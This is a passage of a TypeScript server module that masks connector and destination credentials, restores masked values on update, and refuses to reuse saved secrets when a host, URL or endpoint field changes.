import { coreDestinationsMap, MASKED_SECRET } from "./destinations";
import { PropertyUI } from "./destinations";
import { db } from "../server/db";
import { getServerLog } from "../server/log";
import get from "lodash/get";
import set from "lodash/set";
import unset from "lodash/unset";

import isPlainObject from "lodash/isPlainObject";
import isEqual from "lodash/isEqual";
import { ApiError } from "../shared/errors";

const log = getServerLog("secrets");

/**
 * Get all secret field paths for a destination type
 */
export function getDestinationSecretPaths(destinationType: string): string[] {
  const destination = coreDestinationsMap[destinationType];
  if (!destination) {
    return [];
  }

  const secretPaths: string[] = [];
  const credentialsUi = destination.credentialsUi || {};

  // Check each field in credentialsUi for password: true
  Object.entries(credentialsUi).forEach(([fieldName, fieldUi]) => {
    const ui = fieldUi as PropertyUI;
    if (ui.password) {
      secretPaths.push(fieldName);
    }
  });

  return secretPaths;
}

/**
 * Names of the fields of a destination type that decide where its secrets are sent (`target: true` in `credentialsUi`)
 */
export function getDestinationTargetKeys(destinationType: string): string[] {
  const credentialsUi = coreDestinationsMap[destinationType]?.credentialsUi || {};
  return Object.entries(credentialsUi)
    .filter(([, ui]) => (ui as PropertyUI).target)
    .map(([fieldName]) => fieldName);
}

type NoUsableSpec = "missing" | "empty" | "malformed" | "error";

const NO_SPEC_WARNING_EVERY_MS = 5 * 60 * 1000;
const NO_SPEC_WARNING_KEYS_MAX = 1000;
const lastNoSpecWarning = new Map<string, number>();

/**
 * One warning per package@version every five minutes. Package and version are strings any member can send, so the
 * list of what was warned about stays small. Only the name and the reason are logged, never a credential.
 */
function warnNoUsableSpec(packageName: string, version: string, reason: NoUsableSpec) {
  const key = `${packageName}@${version}`;
  const now = Date.now();
  const last = lastNoSpecWarning.get(key);
  if (last !== undefined && now - last < NO_SPEC_WARNING_EVERY_MS) {
    return;
  }
  lastNoSpecWarning.delete(key);
  lastNoSpecWarning.set(key, now);
  if (lastNoSpecWarning.size > NO_SPEC_WARNING_KEYS_MAX) {
    lastNoSpecWarning.delete(lastNoSpecWarning.keys().next().value as string);
  }
  log
    .atWarn()
    .log(
      `No usable connector spec for ${key} (${reason}): masking every credential value of its services until the spec exists`
    );
}

/**
 * A path to a secret: a dotted string (`credentials.password`, from a connector spec, where keys are plain names) or a
 * list of keys. Credentials of a service can have any key (`a.b`, `a[0]`, `__proto__`), and a string path would be
 * read as several keys, so the paths built from the data itself are lists and are only read by the own-key helpers.
 */
export type SecretPath = string | string[];

const hasOwn = (node: any, key: string) => node !== null && typeof node === "object" && Object.hasOwn(node, key);
const getOwn = (node: any, keys: string[]) => {
  for (const key of keys) {
    if (!hasOwn(node, key)) {
      return undefined;
    }
    node = node[key];
  }
  return node;
};
const defineOwn = (node: any, key: string, value: any) =>
  Object.defineProperty(node, key, { value, enumerable: true, writable: true, configurable: true });
const keysOf = (path: SecretPath): string[] => (Array.isArray(path) ? path : path.split("."));
const valueAt = (obj: any, path: SecretPath) => (Array.isArray(path) ? getOwn(obj, path) : get(obj, path));
const labelOf = (path: SecretPath) => keysOf(path).join(".");

/**
 * Paths of every value under `credentials` of the given objects (a stored service, an incoming patch). Plain objects
 * are walked by key and arrays by index, down to the leaf, because the guard in `assertSecretsStayWithTarget` asks
 * for each secret separately: masking a whole group would let a patch with one nested field count as supplying it all.
 * Masking an entry keeps the shape of the value, which the editor and a clone depend on.
 */
function credentialLeafPaths(sources: any[]): string[][] {
  const paths = new Map<string, string[]>();
  const walk = (node: any, path: string[]) => {
    if (isPlainObject(node)) {
      Object.keys(node).forEach(key => walk(node[key], [...path, key]));
    } else if (Array.isArray(node)) {
      node.forEach((item, index) => walk(item, [...path, String(index)]));
    } else {
      paths.set(JSON.stringify(path), path);
    }
  };
  for (const source of sources) {
    if (source?.credentials !== undefined && source?.credentials !== null) {
      walk(source.credentials, ["credentials"]);
    }
  }
  return [...paths.values()];
}

/**
 * What a field of a connector spec can do to the connection (JITSU-285). A spec has no marker for "this is where the credentials are sent", and none of
 * the specs in use carry `format: uri` or `hostname` (read-only query of the connectors in use on 7 Dec 2026: `format` is only ever `date` or `date-time`).
 * What a spec can say is that a field CANNOT move the connection:
 * - `secret`: `airbyte_secret`, handled as a secret
 * - `harmless`: a date or date-time, an `enum` or `const` (a closed list) whose values are not hosts, or anything that is not a string (number, boolean)
 * - `selector`: a closed list whose values are hosts or URLs. It cannot point at an attacker's host, but it chooses between hosts, and each gets the saved
 *   credentials (Airbyte's Qonto connector: its host or a Stoplight mock). A changed choice is a target
 * - `container`: an object, looked into field by field
 * - `free`: any other string (and a list of strings): free text that may be a host, a URL or a domain
 */
export type FieldKind = "secret" | "harmless" | "selector" | "container" | "free";

/**
 * The kinds of the fields of a connector spec by path (`credentials.<path>`), and their `default`s. The editor adds the default of a field to the submission of
 * a stored config that omits it, which is not a change of the field (an omitted field has no value to differ from).
 */
export class ServiceFieldKinds extends Map<string, FieldKind> {
  readonly defaults = new Map<string, unknown>();
}

// A free-form string that is on this list is an identifier or a setting that cannot move the connection, so a changed one does not make the user enter the
// secrets again. Reviewed against the 378 fields of the connector specs in use on 7 Dec 2026 (200 of them free-form strings). A name that is NOT here
// is treated as a target when it changes: a field a connector adds later is safe until someone classifies it, at the price of one more password entry.
// `jdbc_url_params` and `reader_options` are deliberately absent: JDBC properties and file reader options can carry a proxy or a socket factory.
const HARMLESS_FIELD_NAMES = new Set([
  "client_id",
  "username",
  "user",
  "tunnel_user",
  "email",
  "account_id",
  "account_username",
  "dataset_id",
  "dataset_name",
  "spreadsheet_id",
  "site_id",
  "project_id",
  "job_project_id",
  "project_key",
  "page_id",
  "customer_id",
  "login_customer_id",
  "property_id",
  "location_id",
  "group_id",
  "tenant_id",
  "orgid",
  "database",
  "database_name",
  "schema",
  "auth_source",
  "start_date",
  "end_date",
  "start_datetime",
  "replication_start_date",
  "begin_time",
  "timezone",
  "project_timezone",
  "server_time_zone",
  "server_timezone",
  "period",
  "region",
  "region_name",
  "domain_region",
  "data_center",
  "bucket",
  "role_arn",
  "aws_access_key_id",
  "port",
  "path",
  "folder_path",
  "branch",
  "repository",
  "groups",
  "projects",
  "topic_partitions",
  "topic_pattern",
  "test_topic",
  "attributes_to_return",
  "search_query",
  "custom_reports",
]);

const KIND_RANK: Record<FieldKind, number> = { selector: 4, free: 3, container: 2, secret: 1, harmless: 0 };

/** A value that names a host or an address: a URL with a scheme, or a host name with a top level domain and an optional port and path. "1.2" and "v3.1.4" are not. */
const HOST_LIKE = /^[a-z][a-z0-9+.-]*:\/\/|^([a-z0-9-]+\.)+[a-z]{2,}(:\d+)?(\/.*)?$/i;

/** A closed list is harmless, unless one of its values is a host: then the choice decides where the credentials are sent. */
const closedListKind = (values: unknown[]): FieldKind =>
  values.some(v => typeof v === "string" && HOST_LIKE.test(v.trim())) ? "selector" : "harmless";

function kindOfSpecField(schema: any): FieldKind {
  if (schema.airbyte_secret === true) {
    return "secret";
  }
  const hasOptions = [...(schema.oneOf ?? []), ...(schema.anyOf ?? [])].some((o: any) => isPlainObject(o?.properties));
  if (schema.type === "object" || isPlainObject(schema.properties) || hasOptions) {
    return "container";
  }
  if ("const" in schema || Array.isArray(schema.enum)) {
    return closedListKind([
      ...(Array.isArray(schema.enum) ? schema.enum : []),
      ...("const" in schema ? [schema.const] : []),
    ]);
  }
  const types: string[] = Array.isArray(schema.type) ? schema.type : schema.type ? [schema.type] : [];
  if (types.includes("array")) {
    const items = schema.items;
    if (isPlainObject(items) && ("const" in items || Array.isArray(items.enum))) {
      return closedListKind([
        ...(Array.isArray(items.enum) ? items.enum : []),
        ...("const" in items ? [items.const] : []),
      ]);
    }
    return isPlainObject(items) && items.type === "object" ? "container" : "free";
  }
  if (types.length > 0 && !types.includes("string")) {
    return "harmless";
  }
  if (schema.format === "date" || schema.format === "date-time") {
    return "harmless";
  }
  // a string, or a field that does not say what it is: free text
  return "free";
}

/**
 * The words that say a field holds where a connection goes. Matched as whole words of the field name (`api_endpoint`, `baseUrl`, `server_region`), never as
 * parts of a word: "security" contains "uri", and `security_protocol` is not an address.
 */
const ADDRESS_WORDS = new Set([
  "endpoint",
  "endpoints",
  "host",
  "hosts",
  "hostname",
  "hostnames",
  "url",
  "urls",
  "uri",
  "uris",
  "server",
  "servers",
  "domain",
  "domains",
  "address",
  "addresses",
]);
const isUpperCase = (c: string) => c >= "A" && c <= "Z";
const isLowerCase = (c: string) => c >= "a" && c <= "z";
const isDigit = (c: string) => c >= "0" && c <= "9";
/**
 * The words of a field name: split at anything that is no letter or digit, between a lowercase letter or digit and a capital
 * (`dbHost`), and before the last capital of an initialism followed by a word (`APIUrl` is `API` and `Url`). One pass over
 * the characters: the field names under a secret object are the caller's, and a regular expression that backtracks over a long
 * run of capitals or digits takes time quadratic in the length of the name.
 */
const nameWords = (key: string): string[] => {
  const words: string[] = [];
  let start = -1;
  for (let i = 0; i < key.length; i++) {
    const c = key[i];
    if (!isUpperCase(c) && !isLowerCase(c) && !isDigit(c)) {
      if (start >= 0) {
        words.push(key.slice(start, i));
        start = -1;
      }
      continue;
    }
    if (start < 0) {
      start = i;
      continue;
    }
    const previous = key[i - 1];
    if (
      isUpperCase(c) &&
      (isLowerCase(previous) || isDigit(previous) || (isUpperCase(previous) && isLowerCase(key[i + 1] ?? "")))
    ) {
      words.push(key.slice(start, i));
      start = i;
    }
  }
  if (start >= 0) {
    words.push(key.slice(start));
  }
  return words;
};
// the number of a second address (`host2`, `url1`, `baseurl2`) does not change what the word is
const withoutNumber = (word: string): string => {
  let end = word.length;
  while (end > 0 && isDigit(word[end - 1])) {
    end--;
  }
  return word.slice(0, end).toLowerCase();
};
const namesAnAddress = (key: string): boolean => nameWords(key).some(word => ADDRESS_WORDS.has(withoutNumber(word)));

// Names of addresses that are not made of an address word (`api_base`: a base URL, `shop`: the store's domain...). They were found
// in production connector specs, where the whole-word rule missed them (see CONNECTION_TARGET_KEY).
const ADDRESS_ALIASES = /api_?base|instance_?connection_?name|connection_?string|^shop$/i;
// A compact lowercase name (`baseurl`, `dbhost`, `serveraddress`) is one word that the whole-word rule cannot split. What
// makes it an address is how it ends: a word that ends with an address word. The loose substring rule would take
// `security_token` for one (`uri` inside `security`), the ending does not. A few ordinary words end that way too.
const ADDRESS_ENDINGS = /(host|hostname|url|uri|address|endpoint|server|domain)s?$/;
const NOT_ADDRESS_WORDS = new Set(["ghost", "ghosts", "curl", "hurl", "furl", "observer", "observers"]);
const endsWithAddressWord = (key: string): boolean =>
  nameWords(key)
    .map(withoutNumber)
    .some(word => ADDRESS_ENDINGS.test(word) && !NOT_ADDRESS_WORDS.has(word));
/** A name that says the field is an address, by whole words: `security_token` is not one, `security_protocol` neither */
const isAddressName = (key: string): boolean =>
  (namesAnAddress(key) || endsWithAddressWord(key) || ADDRESS_ALIASES.test(key)) && !TLS_KEY.test(key);

/** A field that is a closed list of values: an `enum` or a `const`, or a list of strings whose items are one. */
function isClosedList(schema: any): boolean {
  const closed = (s: any) => isPlainObject(s) && ("const" in s || Array.isArray(s.enum));
  return closed(schema) || (isPlainObject(schema?.items) && closed(schema.items));
}

/**
 * Classifies every field of a connector spec (`connectionSpecification`), walking `properties`, `oneOf` and `anyOf` the way
 * {@link getServiceSecretPaths} does, so the paths are the ones of the stored config (`credentials.<path>`). When one path is declared in several options
 * the stricter kind wins. Returns nothing for a spec it cannot read: the field-name rule stays in charge then.
 */
export function fieldKindsFromSpec(specs: any): ServiceFieldKinds | undefined {
  const properties = specs?.connectionSpecification?.properties;
  if (!isPlainObject(properties)) {
    return undefined;
  }
  const kinds = new ServiceFieldKinds();
  // every declaration of a path: a field is declared under the properties of its object (shared by every branch) and/or in the branches (oneOf, anyOf)
  const declarations = new Map<string, Array<{ inBranch: boolean; hasDefault: boolean; value?: unknown }>>();
  const set = (path: string, kind: FieldKind) => {
    const known = kinds.get(path);
    if (known === undefined || KIND_RANK[kind] > KIND_RANK[known]) {
      kinds.set(path, kind);
    }
  };
  const walk = (props: any, basePath: string, inBranch: boolean) => {
    for (const [key, schema] of Object.entries(props)) {
      if (!isPlainObject(schema)) {
        continue;
      }
      const path = `${basePath}.${key}`;
      let kind = kindOfSpecField(schema);
      // A closed list of labels, not of hosts, can still choose the host: Airbyte's Qonto connector lists `Production` and `Test Mocked API Server` as its
      // `endpoint` and sends the saved key to whichever one it maps to a host. The values do not say so, the name does: a closed list whose name says it is an
      // address keeps being a target, as it was under the name rule before the spec was read (TLS material excluded, as in the name rule).
      if (kind === "harmless" && isClosedList(schema) && namesAnAddress(key) && !TLS_KEY.test(key)) {
        kind = "selector";
      }
      set(path, kind);
      const hasDefault = (schema as any).default !== undefined && kind !== "container" && kind !== "secret";
      const declared = declarations.get(path) ?? [];
      declared.push({ inBranch, hasDefault, value: hasDefault ? (schema as any).default : undefined });
      declarations.set(path, declared);
      for (const option of [...((schema as any).oneOf ?? []), ...((schema as any).anyOf ?? [])]) {
        if (isPlainObject(option?.properties)) {
          walk(option.properties, path, true);
        }
      }
      if (isPlainObject((schema as any).properties)) {
        walk((schema as any).properties, path, inBranch);
      }
    }
  };
  walk(properties, "credentials", false);
  // An omitted field means its default only where the spec is unambiguous: the field is declared ONCE and outside every oneOf/anyOf branch. A field that
  // appears in branches (alone, repeated, or next to a default under the properties of its object) has a default that depends on the branch the stored config
  // uses, and the editor (which fills in the default of the selected branch) and the connection check (which applies none) do not read it the same way, so
  // exempting any of them could let a changed host pass with the saved credentials. Three rounds of review of 7 Dec 2026 narrowed this rule to its present form;
  // the price is one more password entry when a service with a defaulted branch field is renamed.
  for (const [path, declared] of declarations) {
    if (declared.length === 1 && !declared[0].inBranch && declared[0].hasDefault) {
      kinds.defaults.set(path, declared[0].value);
    }
  }
  return kinds;
}

/** The kinds of the fields of a service's connector spec, or nothing when there is no readable spec (then the field names decide). */
export async function getServiceTargetKinds(
  packageName: string,
  version: string
): Promise<ServiceFieldKinds | undefined> {
  try {
    const sourceSpec = await db.prisma().source_spec.findUnique({
      where: { package_version: { package: packageName, version } },
    });
    return fieldKindsFromSpec(sourceSpec?.specs);
  } catch (error) {
    log.atError().withCause(error).log(`Failed to get the field kinds of ${packageName}@${version}`);
    return undefined;
  }
}

/** {@link getServiceTargetKinds} for a stored or submitted object, if it is a service (a package and a version, and not a known destination type). */
export async function serviceTargetKindsOf(config: any): Promise<ServiceFieldKinds | undefined> {
  if (
    !isPlainObject(config) ||
    typeof config.package !== "string" ||
    typeof config.version !== "string" ||
    (typeof config.destinationType === "string" && coreDestinationsMap[config.destinationType])
  ) {
    return undefined;
  }
  return getServiceTargetKinds(config.package, config.version);
}

/**
 * Get all secret field paths for a service (Airbyte source).
 *
 * `sources` are the objects whose credentials are about to be shown or kept (the service as it is stored).
 * When the connector spec is missing or unusable nothing says which field is a secret, so every value under
 * `credentials` of those objects is one: it is masked on output, a mask is never stored over the real value and the
 * target guard stays on. A usable spec that lists no secret field still gives `[]`.
 */
export async function getServiceSecretPaths(
  packageName: string,
  version: string,
  ...sources: any[]
): Promise<SecretPath[]> {
  let reason: NoUsableSpec;
  try {
    const sourceSpec = await db.prisma().source_spec.findUnique({
      where: {
        package_version: {
          package: packageName,
          version: version,
        },
      },
    });

    if (!sourceSpec) {
      reason = "missing";
    } else if (!sourceSpec.specs) {
      reason = "empty";
    } else {
      const specs = sourceSpec.specs as any;
      const connectionSpec = specs.connectionSpecification;
      if (isPlainObject(connectionSpec?.properties)) {
        return secretPathsOfSpec(connectionSpec.properties, sources);
      }
      reason = "malformed";
    }
  } catch (error) {
    log.atError().withCause(error).log(`Failed to get service secret paths for ${packageName}@${version}`);
    reason = "error";
  }
  warnNoUsableSpec(packageName, version, reason);
  return credentialLeafPaths(sources);
}

/**
 * The secret paths of a connector spec's `properties`, with the entries of the stored lists counted (`sources`). It throws
 * when the spec cannot be read (a field schema that is not an object): {@link getServiceSecretPaths} then falls back to
 * every credential, and a caller that needs to know the fallback happened calls this one itself.
 */
export function secretPathsOfSpec(properties: any, sources: any[]): SecretPath[] {
  return expandEachEntry(serviceSpecSecretPaths(properties), sources);
}

// Stands for "every entry of the array" in a path read from a spec, until the stored arrays say how many there are
const EACH = Symbol("each entry of an array");
type SpecPath = string | (string | typeof EACH)[];

/**
 * Paths of the fields a usable spec marks `airbyte_secret: true`, under `credentials`. A secret inside the items of an
 * array (the API key of a stream's file format, the key of every entry of a list of applications) has a path with `EACH`
 * where the index goes.
 */
function serviceSpecSecretPaths(properties: any): SpecPath[] {
  const secretPaths: SpecPath[] = [];

  const add = (segments: (string | typeof EACH)[]) => {
    // no array on the way: the same dotted path as ever
    secretPaths.push(segments.includes(EACH) ? ["credentials", ...segments] : `credentials.${segments.join(".")}`);
  };

  // One node of the schema, at `segments`: a field of an object, or the items of an array
  function visit(schema: any, segments: (string | typeof EACH)[], isItems: boolean) {
    // A field schema that is not an object says nothing about the field, and a secret could hide behind it: the spec is
    // malformed, so the caller masks every value (the walker has always failed on a null schema, it must keep failing)
    if (schema === null || typeof schema !== "object" || Array.isArray(schema)) {
      throw new Error(`Malformed connector spec: the schema of ${segments.join(".")} is not an object`);
    }
    if (schema.airbyte_secret === true) {
      add(segments);
    }

    // Handle oneOf/anyOf schemas
    if (schema.oneOf || schema.anyOf) {
      const options = schema.oneOf || schema.anyOf;
      options.forEach((option: any) => {
        if (option.properties) {
          findSecretFields(option.properties, segments);
        }
      });
    }

    // Recurse into nested objects (the items of an array are objects without having to say so)
    if ((isItems || schema.type === "object") && schema.properties) {
      findSecretFields(schema.properties, segments);
    }

    // Recurse into the items of an array: one schema for every entry (not the list form, which says one per position)
    if (schema.items && typeof schema.items === "object" && !Array.isArray(schema.items)) {
      visit(schema.items, [...segments, EACH], true);
    }
  }

  // Recursively find all fields with airbyte_secret: true
  function findSecretFields(properties: any, base: (string | typeof EACH)[] = []) {
    Object.entries(properties).forEach(([key, schema]: [string, any]) => {
      visit(schema, [...base, key], false);
    });
  }

  findSecretFields(properties);
  return secretPaths;
}

/**
 * Turns the paths that go through the items of an array into one path per entry the services hold, so every entry's
 * secret is a path of its own, as the fallback paths are. An entry that is not there has no path: masking skips what is
 * not set.
 */
function expandEachEntry(paths: SpecPath[], sources: any[]): SecretPath[] {
  const result: SecretPath[] = [];
  const seen = new Set<string>();
  for (const path of paths) {
    if (typeof path === "string") {
      result.push(path);
      continue;
    }
    for (const source of sources) {
      const walk = (node: any, index: number, trail: string[]) => {
        if (index === path.length) {
          const key = JSON.stringify(trail);
          if (!seen.has(key)) {
            seen.add(key);
            result.push(trail);
          }
          return;
        }
        const segment = path[index];
        if (segment === EACH) {
          if (Array.isArray(node)) {
            node.forEach((entry, i) => walk(entry, index + 1, [...trail, String(i)]));
          }
        } else if (node !== null && typeof node === "object" && hasOwn(node, segment)) {
          walk(node[segment], index + 1, [...trail, segment]);
        }
      };
      walk(source, 0, []);
    }
  }
  return result;
}

/**
 * Mask secret values in an object based on the field paths
 */
export function maskSecrets(obj: any, secretPaths: SecretPath[]): any {
  if (!obj || typeof obj !== "object") {
    return obj;
  }

  const result = JSON.parse(JSON.stringify(obj)); // Deep clone

  for (const path of secretPaths) {
    const value = valueAt(obj, path);
    if (typeof value === "undefined") {
      continue; // We don't mask non-set values
    }
    if (Array.isArray(path)) {
      const parent = getOwn(result, path.slice(0, -1));
      if (path.length > 0 && parent !== null && typeof parent === "object") {
        defineOwn(parent, path[path.length - 1], MASKED_SECRET);
      }
    } else {
      set(result, path, MASKED_SECRET);
    }
  }

  return result;
}

/**
 * Remove masked values from an object before merge. A masked entry of a list is left where it is: removing it would
 * leave a hole (stored as null), and a list is replaced as a whole by a merge.
 */
export function removeMaskedValues(obj: any, secretPaths: SecretPath[]): any {
  if (!obj || typeof obj !== "object") {
    return obj;
  }

  const result = JSON.parse(JSON.stringify(obj)); // Deep clone

  for (const path of secretPaths) {
    if (valueAt(obj, path) !== MASKED_SECRET) {
      continue;
    }
    if (Array.isArray(path)) {
      const parent = getOwn(result, path.slice(0, -1));
      if (path.length > 0 && parent !== null && typeof parent === "object" && !Array.isArray(parent)) {
        delete parent[path[path.length - 1]];
      }
    } else {
      unset(result, path); // Remove the masked value
    }
  }

  return result;
}

/**
 * `value` is `stored` with some of its values replaced by masks: the same lists (same length) and objects (same keys),
 * and every value that is not a mask is equal to the stored one at that place. A mask says only "the stored value
 * here", so it can be trusted only while nothing around it moved. Values the editor puts back by itself (a constant
 * field) are equal to the stored ones, so a list that only had its secrets masked still passes.
 */
export function sameExceptMasks(
  value: any,
  stored: any,
  isSecretAt?: (keys: string[]) => boolean,
  keys: string[] = []
): boolean {
  if (value === MASKED_SECRET) {
    return true;
  }
  // A plain value where the spec says there is a secret is never compared with the stored one: whether it matches
  // would tell a caller who cannot read the secret that a guess is right. This goes before looking inside a list or
  // an object, because a spec can mark such a field secret as a whole, and what is inside it is as secret. What is
  // accepted there is a value masked all the way through, of any shape (a missing spec masks each entry, a usable one
  // the whole field). Its shape is not compared with the stored one either: that would tell a caller who cannot read the
  // field how many entries it has and what they are called.
  if (isSecretAt?.(keys)) {
    return allLeavesMasked(value);
  }
  if (Array.isArray(value)) {
    return (
      Array.isArray(stored) &&
      value.length === stored.length &&
      value.every((item, i) => sameExceptMasks(item, stored[i], isSecretAt, [...keys, String(i)]))
    );
  }
  if (isPlainObject(value)) {
    return (
      isPlainObject(stored) &&
      Object.keys(value).length === Object.keys(stored).length &&
      Object.keys(value).every(
        key => hasOwn(stored, key) && sameExceptMasks(value[key], stored[key], isSecretAt, [...keys, key])
      )
    );
  }
  return isEqual(value, stored);
}

/** The value as the fallback masking returns it: same objects and lists, every other value a mask */
function maskedShape(value: any): any {
  if (Array.isArray(value)) {
    return value.map(maskedShape);
  }
  if (isPlainObject(value)) {
    const copy = {};
    for (const [key, item] of Object.entries(value)) {
      defineOwn(copy, key, maskedShape(item));
    }
    return copy;
  }
  return MASKED_SECRET;
}

const LIST_CHANGED = (path: string[]) =>
  new ApiError(
    `Cannot keep the saved values of ${path.join(
      "."
    )} because the list was changed. Enter the values of the whole list again to continue.`,
    { status: 400 }
  );

// A mask stands for a stored value: with no saved list there is nothing to put back, and dropping the masked entries
// would store a shorter list (or rows with no fields) and report success
const LIST_NOT_SAVED = (path: string[]) =>
  new ApiError(
    `Cannot use the masked values of ${path.join(
      "."
    )} because there is no saved list to take them from. Enter the values of the whole list to continue.`,
    { status: 400 }
  );

/**
 * A value that holds at least one mask and no plain value: empty objects and lists in it do not count, because a missing
 * spec masks the values and leaves those as they are
 */
function allLeavesMasked(value: any): boolean {
  const walk = (node: any): { masks: number; plain: number } => {
    if (node === MASKED_SECRET) {
      return { masks: 1, plain: 0 };
    }
    const children = Array.isArray(node) ? node : isPlainObject(node) ? Object.values(node) : undefined;
    if (!children) {
      return { masks: 0, plain: 1 };
    }
    return children
      .map(walk)
      .reduce((a, c) => ({ masks: a.masks + c.masks, plain: a.plain + c.plain }), { masks: 0, plain: 0 });
  };
  const { masks, plain } = walk(value);
  return masks > 0 && plain === 0;
}

/**
 * `isSecretAt` is given when the connector spec is usable: it says which positions (keys from the service, such as
 * `["credentials", "applications", "0", "app_api_key"]`) the spec marks secret. Every other value is one the caller can
 * read, so a list that holds masks may be compared with the stored one there. Without it any value may be a secret (a
 * missing spec masks all of them) and nothing is compared: only a list masked all the way through is kept.
 */
export type UnmaskOptions = {
  isSecretAt?: (keys: string[]) => boolean;
  /** what the connector spec says about each field of the service (JITSU-285): which fields move the connection */
  kinds?: ServiceFieldKinds;
  /**
   * The kinds of the connector version the submitted service names, when it is not the stored version: the stored spec
   * classifies the fields, but the submitted one supplies the defaults, so a field that is a target in either is one.
   */
  submittedKinds?: ServiceFieldKinds;
  /**
   * A service with no usable connector spec: nothing says which values are secret, so every value under `credentials` is
   * (it is all masked on read). A plain value supplied for an address is then never compared with the stored one.
   */
  allSecret?: boolean;
};

/** Whether the position holds a stored secret: a position of the stored secret paths, or any credential when none is known */
const isStoredSecretAt = (options: UnmaskOptions, keys: (string | number)[]): boolean =>
  options.isSecretAt?.(keys.map(String)) === true || (options.allSecret === true && keys[0] === "credentials");

/** A bare `ServiceFieldKinds` (the JITSU-285 callers) is the same as `{ kinds }`. */
export function asUnmaskOptions(arg?: UnmaskOptions | ServiceFieldKinds): UnmaskOptions {
  return arg instanceof ServiceFieldKinds ? { kinds: arg } : arg ?? {};
}

/**
 * `isSecretAt` for a list of secret paths: the dotted ones of a spec and the key lists of the stored arrays' entries. What is
 * inside a secret is as secret, so a position is secret when it or any parent of it is on the list (a list below a secret
 * object is not public because the spec names only the object).
 */
export function secretPositions(paths: SecretPath[]): (keys: string[]) => boolean {
  const known = new Set(paths.map(path => JSON.stringify(typeof path === "string" ? path.split(".") : path)));
  return keys => keys.some((_key, i) => known.has(JSON.stringify(keys.slice(0, i + 1))));
}

const targetsChanged = (changed: string[]) =>
  new ApiError(
    `Cannot reuse saved secrets because ${changed.join(", ")} changed. Enter the secret values again to continue.`,
    {
      status: 400,
    }
  );

const KEEP_STORED = Symbol("keep stored value");

/**
 * Remove every masked value under `credentials` of a service, whatever the spec lists as secret. A client that read the
 * service while its spec was missing holds masks for ordinary fields (a host) too, and sends them back after the spec
 * has arrived, when only the listed secrets are known: a mask must never be stored over a value.
 *
 * A key with a mask is dropped, so that a merge keeps the stored value. A list is replaced as a whole by a merge, and
 * a mask in it says nothing about which stored entry it stands for once the list was edited (a row deleted in the
 * editor shifts the rest). So a list that holds masks is the stored list with some values masked, untouched, and the stored
 * one is kept, or it is refused. `stored` is the service before the change; a new service has none, so a list that
 * holds masks is refused there too: dropping the masked entries would store a shorter list and report success.
 */
export function removeMaskedCredentials(obj: any, stored?: any): any {
  if (!obj || typeof obj !== "object" || obj.credentials === undefined) {
    return obj;
  }
  const result = JSON.parse(JSON.stringify(obj)); // Deep clone
  if (result.credentials === MASKED_SECRET) {
    delete result.credentials;
    return result;
  }
  const without = (node: any, before: any, path: string[]): any => {
    if (Array.isArray(node)) {
      if (!containsMaskedSecrets(node)) {
        return node;
      }
      if (!Array.isArray(before)) {
        throw LIST_NOT_SAVED(path);
      }
      if (sameExceptMasks(node, before)) {
        return KEEP_STORED;
      }
      throw LIST_CHANGED(path);
    }
    if (isPlainObject(node)) {
      const copy = {};
      for (const [key, value] of Object.entries(node)) {
        if (value !== MASKED_SECRET) {
          const kept = without(value, hasOwn(before, key) ? before[key] : undefined, [...path, key]);
          if (kept !== KEEP_STORED) {
            defineOwn(copy, key, kept);
          }
        }
      }
      return copy;
    }
    return node;
  };
  result.credentials = without(result.credentials, stored?.credentials, ["credentials"]);
  return result;
}

/**
 * Recursively replaces all occurrences of MASKED_SECRET in object with actual values from dbEntity.
 *
 * @param object - The d object being sent
 * @param dbEntity - The original entity from database containing real secret values
 * @param comparedWith - The original entity with schema defaults applied, to tell a changed target from a default
 * @param options - see `UnmaskOptions`
 * @returns A new object with masked secrets replaced by values from db
 */
export function unmaskSecretsFromOriginal(
  object: any,
  dbEntity: any,
  comparedWith: any = dbEntity,
  optionsOrKinds: UnmaskOptions | ServiceFieldKinds = {}
): any {
  const options = asUnmaskOptions(optionsOrKinds);
  if (!object || !dbEntity) {
    return object;
  }

  // `object` is parsed with the schema defaults (a PostHog config without a host gets the default host), the stored
  // config is not, so callers pass the stored one with the same defaults applied to compare against.
  const changedTargets = changedConnectionTargets(object, comparedWith, options);
  // Only signing keys masked (webhook signatureSecret): they sign requests and are never sent to the target
  const onlySigningKeysMasked = maskedPaths(object).every(path => isSigningKey(dbEntity, path[path.length - 1]));
  const breakers = connectionStringBreakers(object, comparedWith);
  if (breakers.fields.length > 0 && !onlySigningKeysMasked && containsMaskedSecrets(object)) {
    throw new ApiError(connectionStringError(breakers), { status: 400 });
  }
  if (changedTargets.length > 0 && !onlySigningKeysMasked) {
    // Restoring the stored password into a config that points somewhere else would send it to that host
    throw targetsChanged(changedTargets);
  }

  // Deep clone object to avoid mutating the original
  const result = JSON.parse(JSON.stringify(object));

  // Recursively find and replace masked secrets
  replaceMaskedSecrets(result, dbEntity, [], options);

  return result;
}

// Fields that decide where a credential is sent. A destination says which ones they are in its schema
// (`target: true` in `credentialsUi`). A service (an Airbyte connector) has no such marker in its spec, so there they
// are guessed from the name: host, url, endpoint, an API base, etc.
// `port` is left out on purpose: the submitted object is parsed with schema defaults, so a default port
// shows up as a difference against a stored config that never had one, and a port alone does not change the host
// `connection_string` (the MongoDB v2 connector: a non-secret string next to a secret password) and a field named exactly
// `shop` (the WooCommerce connector: the store's domain next to its API key and secret) came from the production
// connector specs, where the name rule missed them. `shop` is matched whole so `shop_id` and the like stay out. A name
// list will keep missing fields; replacing it with a rule read from the spec is a separate decision (JITSU-285).
const CONNECTION_TARGET_KEY =
  /host|url|uri|endpoint|server|address|domain|api_?base|instance_?connection_?name|connection_?string|^shop$/i;
// TLS material (`sslServerCA` contains "server") says how to trust the target, not where it is
const TLS_KEY = /ssl|tls|cert/i;

const isEmptyValue = (v: any) =>
  v === undefined ||
  v === null ||
  v === "" ||
  (Array.isArray(v) && v.length === 0) ||
  (isPlainObject(v) && Object.keys(v).length === 0);

/** A list of plain values (ClickHouse and MongoDB `hosts`) is one target value, not a container to look inside. */
const isValueList = (v: any) => Array.isArray(v) && v.every(item => item === null || typeof item !== "object");

type TargetMatcher = {
  isTarget: (key: string, path: (string | number)[]) => boolean;
  /** the value is the default of the spec for this field: for a field that is omitted in the other object it is not a change */
  isSpecDefault?: (key: string, path: (string | number)[], value: unknown) => boolean;
  /** a target is compared as one value (a list of hosts, a parameters object), not looked into */
  isOneValue: (value: any) => boolean;
  /**
   * A field the spec marks secret whose name says it is an address (a connector can mark `api_url` secret because it
   * holds credentials, and still send the saved key to it). Its value is never compared with the stored one: a member
   * could tell a right guess from a wrong one. Only a supplied (not masked) value counts, as a change.
   */
